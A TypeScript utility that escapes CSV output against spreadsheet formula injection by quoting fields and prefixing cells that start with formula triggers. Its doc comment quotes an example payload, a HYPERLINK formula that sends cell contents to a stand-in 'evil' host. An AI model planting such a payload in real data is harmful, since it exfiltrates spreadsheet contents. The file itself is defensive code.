/**
 * CSV serialization safe for spreadsheet apps.
 *
 * Every field is quoted (embedded quotes doubled), and any cell starting
 * with a formula trigger (= + - @ tab CR) is prefixed with an apostrophe
 * so Excel / Sheets / LibreOffice treat it as text. Without this a
 * customer named `=HYPERLINK("https://evil/?"&A1,"click")` turns the
 * export into a data exfiltration or command-execution vector (CSV
 * injection, OWASP).
 */
export function csvCell(value: unknown): string {
  let s = value === null || value === undefined ? "" : value instanceof Date ? value.toISOString() : String(value);
  if (/^[=+\-@\t\r]/.test(s)) s = `'${s}`;
  return `"${s.replace(/"/g, '""')}"`;
}

export function toCsv(header: string[], rows: unknown[][]): string {
  // BOM so Excel opens UTF-8 (Hebrew) correctly; CRLF per RFC 4180.
  return "\uFEFF" + [header, ...rows].map((r) => r.map(csvCell).join(",")).join("\r\n");
}
